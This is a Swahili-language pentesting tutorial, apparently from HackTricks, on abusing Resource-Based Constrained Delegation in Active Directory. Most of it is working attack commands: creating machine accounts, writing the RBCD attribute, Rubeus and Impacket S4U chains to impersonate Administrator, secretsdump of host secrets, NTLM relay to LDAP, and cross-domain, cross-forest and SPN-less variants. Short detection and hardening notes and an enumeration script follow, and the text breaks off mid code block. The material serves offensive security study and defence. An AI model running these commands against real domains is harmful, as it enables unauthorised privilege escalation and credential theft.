# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Uwakilishi uliokabidhiwa wenye vikwazo unaotegemea rasilimali

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Misingi ya uwakilishi uliokabidhiwa wenye vikwazo unaotegemea rasilimali

Uwakilishi uliokabidhiwa wenye vikwazo unaotegemea rasilimali (RBCD) unafanana na [uwakilishi uliokabidhiwa wenye vikwazo](constrained-delegation.md), lakini mwelekeo wa uaminifu umegeuzwa. Uwakilishi wa kawaida uliokabidhiwa wenye vikwazo hurekodi huduma ambazo mtumizi mkuu anaweza kukabidhi kwao; RBCD hurekodi kwenye **rasilimali lengwa** watumizi wakuu wanaoweza kuiga watumiaji ili kufikia rasilimali hiyo.<sup>[[12]](#references)</sup>

Sifa ya kitu lengwa _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ ina maelezo ya usalama yanayotambua watumizi wakuu wanaoruhusiwa kutenda kwa niaba ya utambulisho mwingine ili kufikia rasilimali hiyo.

Tofauti nyingine muhimu ni kwamba mtumizi mkuu mwenye **ruhusa za kuandika za kutosha kwenye akaunti ya mashine** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty`, na haki zinazofanana) anaweza kuweka _**msDS-AllowedToActOnBehalfOfOtherIdentity**_. Kusanidi uwakilishi wa kawaida uliokabidhiwa wenye vikwazo kwa kawaida huhitaji ufikiaji wa kiutawala wenye marupurupu zaidi.<sup>[[1]](#references)</sup>

Kwa usahihi zaidi, kubadilisha mipangilio ya kawaida ya uwakilishi uliokabidhiwa wenye vikwazo kwa kawaida huzuiwa na `SeEnableDelegationPrivilege` kwenye kidhibiti cha kikoa; haki hii kwa kawaida huwa mikononi mwa wasimamizi wenye marupurupu ya juu. RBCD huhamishia uamuzi kwenye maelezo ya usalama ya kitu lengwa, kwa hiyo ufikiaji wa kuandika kwenye sifa husika ya kitu cha kompyuta unaweza kutosha bila haki hiyo ya mtumiaji.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Dhana Mpya

Bendera ya **`TrustedToAuthForDelegation`** katika `userAccountControl` mara nyingi hufafanuliwa kuwa sharti la **S4U2Self**, lakini hilo si sahihi kikamilifu.\
Mtumizi mkuu wa huduma mwenye SPN anaweza kuomba S4U2Self bila bendera hiyo. Ikiwa kuna `TrustedToAuthForDelegation`, tiketi ya huduma inayorejeshwa inaweza **kusambazwa**; bila hiyo, tiketi kwa kawaida **haiwezi kusambazwa**.<sup>[[5]](#references)</sup>

Uwakilishi wa kawaida uliokabidhiwa wenye vikwazo hukataa **TGS isiyoweza kusambazwa** katika hatua ya S4U2Proxy. RBCD inaweza kukubali tiketi hiyo ya S4U2Self wakati maelezo ya usalama ya lengwa yanaidhinisha huduma inayoomba.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Muundo wa shambulio

> Ikiwa una **marupurupu sawa na ya kuandika** kwenye **akaunti ya kompyuta**, unaweza kupata ufikiaji wa marupurupu ya juu kwenye mashine hiyo.

Tuseme kwamba mshambuliaji tayari ana **marupurupu sawa na ya kuandika kwenye kitu cha kompyuta cha mwathiriwa**.

1. Mshambuliaji **anavunja usalama wa** akaunti yenye **SPN** au **anaunda akaunti hiyo** ("Huduma A"). Kwa chaguomsingi, mtumiaji wa kikoa aliyethibitishwa anaweza kuunda hadi vitu 10 vya kompyuta, kulingana na **_MachineAccountQuota_**; kitu cha kompyuta hujumuisha kiotomatiki SPN zinazoweza kutumika.
2. Mshambuliaji **hutumia vibaya haki yake ya WRITE** kwenye kompyuta ya mwathiriwa (Huduma B) ili kusanidi **uwakilishi uliokabidhiwa wenye vikwazo unaotegemea rasilimali, na kuruhusu Huduma A kuiga mtumiaji yeyote** kwenye kompyuta hiyo ya mwathiriwa (Huduma B).
3. Mshambuliaji hutumia Rubeus kufanya **shambulio kamili la S4U** (S4U2Self na S4U2Proxy) kutoka Huduma A hadi Huduma B kwa niaba ya mtumiaji **mwenye ufikiaji wa marupurupu ya juu kwa Huduma B**.
   1. S4U2Self (kutoka akaunti ya SPN iliyovunjwa au iliyoundwa): omba **TGS inayomwakilisha Msimamizi kwa Huduma A** (haiwezi kusambazwa).
   2. S4U2Proxy: tumia **TGS hiyo isiyoweza kusambazwa** kuomba tiketi ya huduma inayomwakilisha **Msimamizi** kwa **mashine mwenyeji wa mwathiriwa**.
   3. Tiketi isiyoweza kusambazwa bado inaweza kufanya kazi katika mtiririko huu wa RBCD kwa sababu Huduma A imeidhinishwa katika maelezo ya usalama ya rasilimali lengwa.
4. Mshambuliaji anaweza **kupitisha tiketi** na **kuiga utambulisho wa** mtumiaji ili kupata **ufikiaji wa ServiceB ya mwathiriwa**.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` hufunga njia ya kawaida ya kuunda kompyuta, lakini haiondoi haki za kuandika kwenye kipengee cha kompyuta lengwa wala udhibiti wa akaunti iliyopo. Mtumiaji wa kawaida anayedhibitiwa asiye na SPN wakati mwingine anaweza kutumiwa kama mkuu anayekabidhi kupitia [mbinu ya U2U isiyo na SPN](#spn-less-cross-domain--cross-forest-rbcd), ikiwemo ndani ya kikoa kimoja. Njia hiyo bado inahitaji haki halali ya kuandika ya RBCD, udhibiti wa vitambulisho vya mtumiaji anayekabidhi, utambulisho unaoigwa unaoweza kukabidhiwa, tabia ya usimbaji fiche ya Kerberos inayooana, na mabadiliko ya NT hash yanayovuruga akaunti. Zichukulie hizi kama masharti ya awali tofauti; sifa tupu ya RBCD au quota ya sifuri pekee haithibitishi kufanikiwa wala usalama.

Kielezi kilichopo cha RBCD kinaweza pia kutaja **kikundi** badala ya kompyuta inayokabidhi moja kwa moja. Ikiwa unadhibiti akaunti ya kompyuta yenye SPN na unaweza kuiongeza kwenye kikundi hicho, uanachama huo mpya unaweza kutoa njia ya ukabidhi bila kubadilisha sifa ya RBCD ya kompyuta lengwa. Kagua ACL ya kikundi inayodhibiti uandishi wa uanachama (ikiwemo ACE za kukataa), uanachama uliopachikwa na usasishaji wa tokeni, SID ya mdhamini kwenye kielezi, vizuizi vya ukabidhi vya akaunti inayoigwa, na SPN ya huduma lengwa kabla ya kuhitimisha kuwa njia hiyo inafanya kazi.

Ili kuangalia _**MachineAccountQuota**_ ya kikoa, unaweza kutumia:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Shambulio

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Kuunda Kipengee cha Kompyuta

Unaweza kuunda kipengee cha kompyuta ndani ya kikoa kwa kutumia **[powermad](https://github.com/Kevin-Robertson/Powermad):**<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Kusanidi Ukabidhi Wenye Vizuizi Unaotegemea Rasilimali

**Kutumia moduli ya PowerShell ya Active Directory**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**Kutumia powerview**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Kutekeleza shambulio kamili la S4U (Windows/Rubeus)

Kwanza kabisa, tuliunda kipengee kipya cha Kompyuta kwa kutumia nenosiri `123456`, kwa hiyo tunahitaji hash ya nenosiri hilo:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Hii itachapisha hash za RC4 na AES za akaunti hiyo.\
Sasa, shambulio linaweza kutekelezwa:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Unaweza kutengeneza tiketi zaidi za huduma zaidi kwa kuziomba mara moja tu ukitumia param ya `/altservice` ya Rubeus:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Watumiaji wanaweza kutiwa alama kuwa **"Akaunti ni nyeti na haiwezi kukabidhiwa."** Ikiwa alama hiyo imewezeshwa, akaunti haiwezi kuigwa kupitia mtiririko huu wa ukabidhi. BloodHound huonyesha sifa hii wakati wa uchanganuzi.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Zana za Linux: RBCD kuanzia mwanzo hadi mwisho kwa Impacket (2024 na kuendelea)

Ikiwa unafanya kazi kutoka Linux, unaweza kutekeleza mfuatano mzima wa RBCD kwa kutumia zana rasmi za Impacket:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Vidokezo
- Ikiwa uwekaji sahihi wa LDAP/LDAPS umetekelezwa kwa lazima, tumia `impacket-rbcd -use-ldaps ...`.
- Pendelea funguo za AES; vikoa vingi vya kisasa huzuia RC4. Impacket na Rubeus zinaunga mkono matumizi ya AES pekee.
- Impacket inaweza kubadilisha `sname` (“AnySPN”) kwa baadhi ya zana, lakini pata SPN sahihi inapowezekana (k.m., CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>RBCD ya kuakisi kwa mjumbe wa Kerberos pekee asiye na SPN

Mtumiaji aliyeathiriwa mwenye **`msDS-AllowedToDelegateTo` lakini asiye na SPN au `TrustedToAuthForDelegation`** hawezi kutoa tiketi ya ushahidi inayoweza kusafirishwa inayohitajika kwa [uwakilishaji wenye masharti wa Kerberos pekee](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) kwa S4U2Self ya kawaida.<sup>[[1]](#references)[[18]](#references)</sup> Ikiwa mtumiaji huyo anaweza kuandika RBCD kwenye kitu chake cha AD **mwenyewe** , akaunti yenye SPN inayodhibitiwa na mshambuliaji inaweza kwanza kukabidhi *kwa mtumiaji* .<sup>[[1]](#references)[[18]](#references)</sup> Hatua hii ya RBCD hutoa tiketi inayoweza kusafirishwa ya mtumiaji anayeigwa kwa akaunti isiyo na SPN, ambayo huwa ushahidi wa S4U2Proxy ya pili kwa SPN iliyo kwenye orodha ya akaunti iliyoathiriwa ya ruhusa za kawaida za uwakilishaji.<sup>[[18]](#references)[[19]](#references)</sup>

Kwa hatua ya kwanza isiyo na SPN, ombi la S4U2Proxy la akaunti saidizi lazima litumie **U2U**: `enc-tkt-in-skey` husababisha KDC kusimba tiketi kwa kutumia ufunguo wa kipindi cha TGT wa mjumbe badala ya kutafuta ufunguo wa SPN.<sup>[[18]](#references)[[19]](#references)</sup> KDC pia inahitaji biti ya RBCD katika `PA-PAC-OPTIONS`, TGT ya mjumbe, na tiketi ya ushahidi ya S4U2Self.<sup>[[18]](#references)[[20]](#references)</sup> Toleo la uma la Impacket `getST.py` la mwandishi linaongeza `-nospn` na `-tgt` kwa ombi hili; usaidizi wa `-nospn`/`-tgt` umo kwenye PR #2324 ya Impacket ya chanzo, kwa hiyo tumia uma uliounganishwa badala ya kudhani kuwa `getST.py` ya kawaida inasaidia hatua hiyo.<sup>[[18]](#references)[[20]](#references)</sup>

Mfano huu unadhania kwamba `svc_web` imeathiriwa, inaweza kuandika sifa yake ya RBCD, na inaruhusiwa kukabidhi kwa `host/dc01.corp.local`. Pia unadhania kuwa akaunti saidizi yenye SPN inaweza kuundwa, RC4 inaruhusiwa, na `Administrator` aliyechaguliwa anaweza kukabidhiwa. Omba **TGT ya RC4** kwa kutumia heshi ya NT ya akaunti iliyoathiriwa. Tekeleza **ya kwanza** ya `getST.py` kutoka kwenye uma ya mwandishi; kagua matokeo ya `describeTicket.py` na utumie **ufunguo wa kipindi cha TGT ya RC4** ulioonyeshwa hapa chini. `getST.py` ya mwisho inaweza kuwa toleo la kawaida la Impacket. Tekeleza ombi la TGT **kabla** ya kubadilisha heshi ya NT; mabadiliko haya huvuruga akaunti ya huduma hadi nenosiri lake liwekwe upya.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

Tofauti na [njia ya RBCD isiyo na SPN iliyo hapa chini](#spn-less-cross-domain--cross-forest-rbcd), mnyororo huu hutumia akaunti isiyo na SPN kama **lengwa la RBCD na kisha mjumbe wa KCD ya kawaida**. Bado inahitaji akaunti nyingine inayodhibitiwa yenye SPN. Ikiwa `MachineAccountQuota=0`, akaunti ya SPN ambayo tayari inadhibitiwa inaweza kuchukua nafasi ya kompyuta mpya; kiwango cha sifuri pekee hakizuii njia hii.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>RBCD kati ya vikoa na misitu ya vikoa

Ikiwa **mtu mkuu mjumbe** unayemdhibiti yuko katika **kikoa tofauti** (au hata **msitu tofauti**) na **kompyuta ya rasilimali**, matumizi mabaya bado ni **RBCD**, lakini mtiririko wa tiketi si tena ule wa kawaida wa kikoa kimoja `S4U2Self -> S4U2Proxy`.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>RBCD kati ya vikoa: sanidi mtu mkuu wa kigeni kwa kutumia SID

Unapoweka `msDS-AllowedToActOnBehalfOfOtherIdentity` kutoka **kikoa tofauti**, huenda mashine/mtumiaji wa kigeni **asiweze kutafutwa kwa jina** katika LDAP ya kikoa lengwa. Katika hali hiyo, sanidi ingizo la uwakilishaji kwa kutumia **SID** ya mtu mkuu wa kigeni badala ya sAMAccountName/UPN yake.

Hili ni muhimu hasa unapopeleka NTLM kwa LDAP kwa kutumia `ntlmrelayx.py`:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` huiambia `ntlmrelayx.py` ichukulie `--escalate-user` kama SID, jambo linalohitajika akaunti inayokabidhi mamlaka inapokuwa ya nje ya kikoa lengwa.
- Hata kama zana itaonyesha `User not found in LDAP`, uandishi wa ukabidhi mamlaka bado unaweza kufanikiwa kwa sababu descriptor ya usalama huhifadhi SID ya nje moja kwa moja.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>RBCD kati ya vikoa: mfuatano wa S4U wa maeneo tofauti

Baada ya principal ya nje kuongezwa kwenye `msDS-AllowedToActOnBehalfOfOtherIdentity`, mtiririko unaofanya kazi kati ya vikoa ni huu:<sup>[[9]](#references)[[13]](#references)</sup>

1. Pata **TGT** ya principal inayokabidhi mamlaka kutoka kwenye kikoa chake.
2. Omba **referral TGT** ya `krbtgt/<target-domain>`.
3. Omba **referral ya S4U2Self ya maeneo tofauti** kwa ajili ya mtumiaji anayeigwa kwenye DC ya kikoa lengwa.
4. Omba tiketi halisi ya **S4U2Self** ya mtumiaji huyo, ukiwa tena katika kikoa cha anayekabidhi mamlaka.
5. Tekeleza **S4U2Proxy** katika kikoa cha anayekabidhi mamlaka ili kupata tiketi ya rufaa ya kikoa lengwa.
6. Tekeleza **S4U2Proxy** ya mwisho kwenye DC ya kikoa lengwa ili kupata tiketi ya huduma ya `cifs/host.target`, `host/host.target`, n.k.

Hii ndiyo sababu zana za kawaida za Linux mara nyingi hushindwa kutumia RBCD kati ya vikoa:<sup>[[9]](#references)</sup>
- **realm** ya ombi huenda ikahitaji kuwa tofauti na realm ya TGT iliyotumiwa kwenye `TGS-REQ`
- mfuatano huo unahitaji **hatua huru za S4U2Proxy**, si `S4U2Self` pekee au `S4U2Self` ikifuatiwa mara moja na `S4U2Proxy` moja tu

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>RBCD kati ya vikoa kutoka Linux

Synacktiv ilichapisha utekelezaji wa Impacket wa `getST.py` unaoiga mfuatano wa maeneo tofauti kutoka Linux kwa kushughulikia KDC mbili moja kwa moja:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

Kwa matumizi ya kiutendaji, hoja mpya ni:
- `-dc-ip`: DC ya kikoa **kinachokabidhi mamlaka**
- `-targetdomain`: kikoa cha **kompyuta ya rasilimali**
- `-targetdc`: DC ya kikoa cha **rasilimali**

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Vikwazo vya RBCD kati ya misitu

RBCD kati ya misitu ina kizuizi muhimu: **mtumiaji anayeigwa lazima awe wa msitu mmoja na principal inayokabidhi mamlaka**. Kwa maneno mengine, ikiwa akaunti ya kompyuta unayoidhibiti iko kwenye `valhalla.local` na rasilimali lengwa iko kwenye `asgard.local`, kwa kawaida **huwezi** kuwaiga watumiaji wowote wa `asgard.local` ili wafikie rasilimali hiyo kupitia RBCD.<sup>[[9]](#references)</sup>

Bado inaweza kutumiwa vibaya katika hali zifuatazo:
- mtumiaji wa **msitu unaokabidhi mamlaka** ni **msimamizi wa ndani** (au ana mamlaka mengine) kwenye seva pangishi ya rasilimali katika msitu mwingine
- uaminifu huruhusu njia inayohitajika ya uthibitishaji, na SID ya kigeni inakubaliwa katika kifafanuzi cha usalama cha kompyuta lengwa

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Mambo ya kipekee ya itifaki ya RBCD kati ya misitu

RBCD kati ya misitu si tu “kati ya vikoa pamoja na uaminifu”. Mchakato unaozingatiwa una mambo mawili ya kipekee ambayo zana za kawaida hazijashughulikia kihistoria:<sup>[[9]](#references)</sup>

1. Ombi la ziada la **S4U2Proxy** linaloweka **`PA-PAC-OPTIONS=branch-aware`**
2. Tiketi ya mwisho ya huduma ambayo inaweza kurejeshwa kwa kutumia **RC4** hata pale aina nyingine za usimbaji zinapoombwa

Mchakato wa vitendo ni:

1. Pata TGT ya mkuu anayekabidhi katika msitu A.
2. Omba **S4U2Self** kwa ajili ya mtumiaji anayeigwa katika msitu A.
3. Omba **S4U2Proxy** katika msitu A ili kupata TGT ya rufaa ya msitu B.
4. Tuma ombi la pili la **S4U2Proxy** katika msitu A **bila** tiketi ya S4U2Self kama tiketi ya ziada, lakini ukiwasha `branch-aware`, ili kupata TGT nyingine ya rufaa ya msitu B.
5. Hiari: omba tiketi ya kawaida ya huduma katika msitu B kwa ajili ya mkuu anayekabidhi (tiketi hii haihitajiki kwa matumizi mabaya ya mwisho).
6. Tumia tiketi za rufaa kutoka hatua ya 3 na 4 kuomba tiketi ya mwisho ya **S4U2Proxy** katika msitu B, kwa mtumiaji wa msitu A anayeigwa, kuelekea SPN lengwa.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>RBCD kati ya misitu kutoka Linux

Tawi hilohilo la Synacktiv Impacket linaongeza swichi ya `-forest` kwa mantiki hii:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>RBCD ya kujirudia katika vikoa vingi (vikoa 3 au zaidi)

Katika **misitu yenye vikoa vingi**, **S4U2Self** na **S4U2Proxy** zinaweza **kujirudia** badala ya kusimama baada ya rufaa moja:

- **S4U2Self ya kujirudia**: `S4U2Self` ya kwanza hutumwa kwa **kikoa cha mtumiaji anayeigwa**, na hupitia miunganisho ya kati ya kikoa kikuu na vidogo kwa kutumia rufaa za kawaida za `TGS-REQ` za `krbtgt/<REALM>`, kisha **`S4U2Self` ya mwisho** hutumwa katika **kikoa chake mkuu anayekabidhi**.
- Hii inamaanisha kuwa **kumiliki TGT tu** ya akaunti ya mashine kunaweza kutosha kumwezesha mtu kuiga **msimamizi kutoka kikoa kingine katika msitu huohuo** na kuomba `cifs/host`, `host/host`, `wsman/host`, n.k.
- **S4U2Proxy ya kujirudia** hufuata mnyororo wa uaminifu vivyo hivyo: miunganisho ya kati hutumia tena tiketi iliyotangulia kama TGT huku ikiomba rufaa inayofuata ya `krbtgt/<REALM>`, na ni muunganisho wa mwisho pekee unaorejesha tiketi ya mwisho ya huduma.<sup>[[10]](#references)</sup>

Mfano wa vitendo ndani ya msitu mmoja ni:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>RBCD kati ya vikoa / misitu bila SPN

Ikiwa **mkuu anayekabidhi ni mtumiaji asiye na SPN**, `S4U2Self` ya mwisho inayojirudia hushindwa kwa **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**. Suluhisho ni **kujaribu tena muunganisho wa mwisho pekee kama `S4U2Self+U2U`**.<sup>[[10]](#references)</sup>

Muhtasari wa mnyororo wa unyanyasaji:

1. Thibitisha utambulisho kwa kutumia **hashi ya NT** ili kuielekeza KDC kutumia **RC4-HMAC (etype 23)**.
2. Omba **`-self -u2u`** kwanza, na utenganishe tiketi hiyo na hatua ya baadaye ya proksi.
3. Toa **ufunguo wa kipindi wa TGT** kwa kutumia `describeTicket.py`.
4. Badilisha **hashi ya NT** ya mtumiaji na **ufunguo huo wa kipindi** kwa kutumia `changepasswd.py -newhashes <session_key>`.
5. Tumia tena tiketi ya `S4U2Self+U2U` kama **`-additional-ticket`** wakati wa ombi tofauti la **`-proxy`** .

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Tahadhari za kiutendaji:

- Wakati **njia ya kwanza ya kuaminika tayari ni msitu mwingine**, pendelea algoriti ya **kuzingatia matawi** (`getST.py ... -forest`) ili kuendana na tabia asilia ya Windows. Ikiwa msitu wa nje unafikiwa tu **baadaye** kwenye mnyororo, mtiririko wa kujirudia usiozingatia matawi bado unaweza kufanya kazi.<sup>[[9]](#references)</sup>
- Kwenye vidhibiti vya kikoa (DC) vya hivi majuzi vya **Windows Server 2022/2025** , kulazimisha RC4 kunaweza kushindwa kwa hitilafu ya **`KDC_ERR_ETYPE_NOSUPP`** kutokana na kuondolewa kwa RC4; hali hii inaweza kufanya **RBCD isiyotumia SPN isiwezekane** , ingawa RBCD ya kawaida inayotumia SPN bado hufanya kazi kwa AES.<sup>[[15]](#references)</sup>
- Tekeleza **`S4U2Self+U2U` kabla ya kubadilisha hashi/nenosiri la mtumiaji**: `SamrChangePasswordUser` **haihesabu upya** funguo za AES za Kerberos za akaunti, kwa hiyo kubadilisha nenosiri kwanza kunaweza kuvuruga maombi ya tiketi yanayofuata.<sup>[[14]](#references)</sup>
- Akaunti inayoigizwa bado lazima **iweze kukabidhiwa**: **Watumiaji Wanaolindwa** na akaunti zenye **`NOT_DELEGATED`** / **"Akaunti ni nyeti na haiwezi kukabidhiwa"** huzuia mnyororo huu.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Vidokezo vya ugunduzi / uimarishaji wa usalama

- Njia za RBCD katika vikoa/misitu tofauti bado kwa kawaida huanzishwa kupitia **matumizi mabaya ya ACL** au **relay-to-LDAP**. Tekeleza **utiaji sahihi wa LDAP** na **ufungamanishaji wa kituo cha LDAP** kwenye DC ili kuvunja njia za kawaida za usanidi.
- Kagua ni nani anayeweza kuandika `msDS-AllowedToActOnBehalfOfOtherIdentity` kwenye vitu vya kompyuta, na utatue SID zilizohifadhiwa, pamoja na **wakuu wa usalama wa kigeni**.
- Katika mazingira yenye uaminifu mwingi, kagua **Uthibitishaji Teule**, **uchujaji wa SID**, na iwapo watumiaji kutoka msitu wa nje wana haki za **msimamizi wa ndani** kwenye wapangishaji wa rasilimali.

### <span class="translation-source-anchor" id="accessing"></span>Kufikia

Mstari wa mwisho wa amri utafanya **shambulio kamili la S4U na kuingiza TGS** kutoka kwa Administrator kwenye **kumbukumbu** ya mpangishaji lengwa.\
Katika mfano huu, TGS ya huduma ya **CIFS** iliombwa kutoka kwa Administrator, kwa hiyo utaweza kufikia **C$**:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Tumia vibaya tiketi tofauti za huduma

Pata maelezo kuhusu [**tiketi za huduma zinazopatikana hapa**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Kuhesabu, kukagua na kusafisha

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>Hesabu kompyuta zilizosanidiwa kwa RBCD

PowerShell (kusimbua SD ili kutatua SID):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (kusoma au kufuta kwa amri moja):

```bash
# Read who can delegate to VICTIM
